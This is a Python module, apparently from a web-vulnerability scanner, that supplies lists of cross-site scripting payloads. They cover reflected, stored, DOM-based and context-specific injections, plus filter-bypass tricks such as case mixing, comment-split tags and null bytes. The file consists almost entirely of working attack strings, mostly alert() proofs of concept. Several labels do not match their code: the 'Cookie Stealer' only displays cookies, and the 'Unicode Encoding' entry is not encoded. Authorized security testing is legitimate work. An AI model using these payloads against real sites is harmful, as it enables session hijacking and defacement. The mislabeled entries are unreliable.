"""
XSS Payload Module
Contains various XSS payloads for testing
"""

class XSSPayloads:
    def __init__(self):
        self.reflected_payloads = self._build_reflected_payloads()
        self.stored_payloads = self._build_stored_payloads()
        self.dom_payloads = self._build_dom_payloads()
    
    def get_reflected_payloads(self):
        """Get payloads for reflected XSS testing"""
        return self.reflected_payloads
    
    def get_stored_payloads(self):
        """Get payloads for stored XSS testing"""
        return self.stored_payloads
    
    def get_dom_payloads(self):
        """Get payloads for DOM-based XSS testing"""
        return self.dom_payloads
    
    def _build_reflected_payloads(self):
        """Build list of reflected XSS payloads"""
        return [
            {
                'name': 'Basic Script Alert',
                'payload': '<script>alert("XSS")</script>',
                'description': 'Basic script tag with alert function'
            },
            {
                'name': 'Image Onerror',
                'payload': '<img src=x onerror=alert("XSS")>',
                'description': 'Image tag with onerror event handler'
            },
            {
                'name': 'SVG Onload',
                'payload': '<svg onload=alert("XSS")>',
                'description': 'SVG element with onload event'
            },
            {
                'name': 'Body Onload',
                'payload': '<body onload=alert("XSS")>',
                'description': 'Body tag with onload event'
            },
            {
                'name': 'Input Onfocus',
                'payload': '<input onfocus=alert("XSS") autofocus>',
                'description': 'Input field with onfocus and autofocus'
            },
            {
                'name': 'JavaScript URL',
                'payload': 'javascript:alert("XSS")',
                'description': 'JavaScript protocol URL'
            },
            {
                'name': 'Iframe Src',
                'payload': '<iframe src="javascript:alert(\'XSS\')"></iframe>',
                'description': 'Iframe with JavaScript source'
            },
            {
                'name': 'Details Ontoggle',
                'payload': '<details ontoggle=alert("XSS") open>',
                'description': 'Details element with ontoggle event'
            },
            {
                'name': 'Video Onerror',
                'payload': '<video><source onerror="alert(\'XSS\')">',
                'description': 'Video source with onerror event'
            },
            {
                'name': 'Form Action',
                'payload': '<form action="javascript:alert(\'XSS\')"><input type=submit>',
                'description': 'Form with JavaScript action'
            },
            {
                'name': 'Encoded Script',
                'payload': '&lt;script&gt;alert("XSS")&lt;/script&gt;',
                'description': 'HTML encoded script tag'
            },
            {
                'name': 'Double Encoded',
                'payload': '%253Cscript%253Ealert("XSS")%253C/script%253E',
                'description': 'Double URL encoded script'
            },
            {
                'name': 'Polyglot Payload',
                'payload': 'javascript:/*--></title></style></textarea></script></xmp><svg/onload=\'+/"/+/onmouseover=1/+/[*/[]/+alert("XSS")//\'>',
                'description': 'Polyglot payload that works in multiple contexts'
            },
            {
                'name': 'Template Payload',
                'payload': '${alert("XSS")}',
                'description': 'Template literal injection'
            },
            {
                'name': 'Cookie Stealer',
                'payload': '<script>alert(document.cookie)</script>',
                'description': 'Script to steal cookies'
            }
        ]
    
    def _build_stored_payloads(self):
        """Build list of stored XSS payloads"""
        return [
            {
                'name': 'Persistent Script',
                'payload': '<script>alert("Stored XSS")</script>',
                'description': 'Basic stored XSS payload'
            },
            {
                'name': 'Persistent Image Onerror',
                'payload': '<img src=x onerror=alert("Stored XSS")>',
                'description': 'Stored XSS using image onerror'
            },
            {
                'name': 'Comment Injection',
                'payload': '<!-- <script>alert("Stored XSS")</script> -->',
                'description': 'XSS hidden in HTML comments'
            },
            {
                'name': 'Style Injection',
                'payload': '<style>body{background:url("javascript:alert(\'Stored XSS\')")}</style>',
                'description': 'XSS through CSS style injection'
            },
            {
                'name': 'Link Href',
                'payload': '<a href="javascript:alert(\'Stored XSS\')">Click me</a>',
                'description': 'XSS through link href attribute'
            },
            {
                'name': 'Meta Refresh',
                'payload': '<meta http-equiv="refresh" content="0;url=javascript:alert(\'Stored XSS\')">',
                'description': 'XSS through meta refresh'
            },
            {
                'name': 'Object Data',
                'payload': '<object data="javascript:alert(\'Stored XSS\')">',
                'description': 'XSS through object data attribute'
            },
            {
                'name': 'Embed Src',
                'payload': '<embed src="javascript:alert(\'Stored XSS\')">',
                'description': 'XSS through embed src'
            },
            {
                'name': 'Base Href',
                'payload': '<base href="javascript:alert(\'Stored XSS\')//">',
                'description': 'XSS through base href manipulation'
            },
            {
                'name': 'Time Delayed',
                'payload': '<script>setTimeout(function(){alert("Delayed Stored XSS")},3000)</script>',
                'description': 'Time-delayed stored XSS'
            }
        ]
    
    def _build_dom_payloads(self):
        """Build list of DOM-based XSS payloads"""
        return [
            {
                'name': 'Hash Fragment',
                'payload': '#<script>alert("DOM XSS")</script>',
                'description': 'DOM XSS through URL hash'
            },
            {
                'name': 'Search Parameter',
                'payload': '?search=<script>alert("DOM XSS")</script>',
                'description': 'DOM XSS through search parameter'
            },
            {
                'name': 'Document Write',
                'payload': '<script>document.write("<img src=x onerror=alert(\'DOM XSS\')>")</script>',
                'description': 'DOM XSS through document.write'
            },
            {
                'name': 'innerHTML Injection',
                'payload': '<img src=x onerror="this.parentNode.innerHTML=\'<script>alert(\\\'DOM XSS\\\')</script>\'">',
                'description': 'DOM XSS through innerHTML manipulation'
            },
            {
                'name': 'Location Hash',
                'payload': '<script>if(location.hash)eval(location.hash.substr(1))</script>#alert("DOM XSS")',
                'description': 'DOM XSS using location.hash evaluation'
            }
        ]
    
    def get_payload_by_context(self, context):
        """Get payloads suitable for specific contexts"""
        context_payloads = {
            'attribute': [
                '" onmouseover="alert(\'XSS\')" "',
                '\' onmouseover=\'alert("XSS")\' \'',
                'javascript:alert("XSS")'
            ],
            'script': [
                ';alert("XSS");//',
                '</script><script>alert("XSS")</script>',
                'String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41)'
            ],
            'url': [
                'javascript:alert("XSS")',
                'data:text/html,<script>alert("XSS")</script>',
                'vbscript:alert("XSS")'
            ],
            'css': [
                'expression(alert("XSS"))',
                'url("javascript:alert(\'XSS\')")',
                '/**/alert("XSS")/**/'
            ]
        }
        
        return context_payloads.get(context, self.reflected_payloads)
    
    def get_filter_bypass_payloads(self):
        """Get payloads designed to bypass common filters"""
        return [
            {
                'name': 'Case Variation',
                'payload': '<ScRiPt>alert("XSS")</ScRiPt>',
                'description': 'Mixed case to bypass filters'
            },
            {
                'name': 'Comment Breaking',
                'payload': '<scr<!---->ipt>alert("XSS")</scr<!---->ipt>',
                'description': 'HTML comments to break keywords'
            },
            {
                'name': 'Null Byte',
                'payload': '<script\x00>alert("XSS")</script>',
                'description': 'Null byte injection'
            },
            {
                'name': 'Unicode Encoding',
                'payload': '<script>alert("XSS")</script>',
                'description': 'Unicode encoded characters'
            },
            {
                'name': 'Alternative Event',
                'payload': '<marquee onstart=alert("XSS")>',
                'description': 'Less common event handler'
            },
            {
                'name': 'Self-Closing Tag',
                'payload': '<script/src=data:,alert("XSS")></script>',
                'description': 'Self-closing script with external source'
            }
        ]
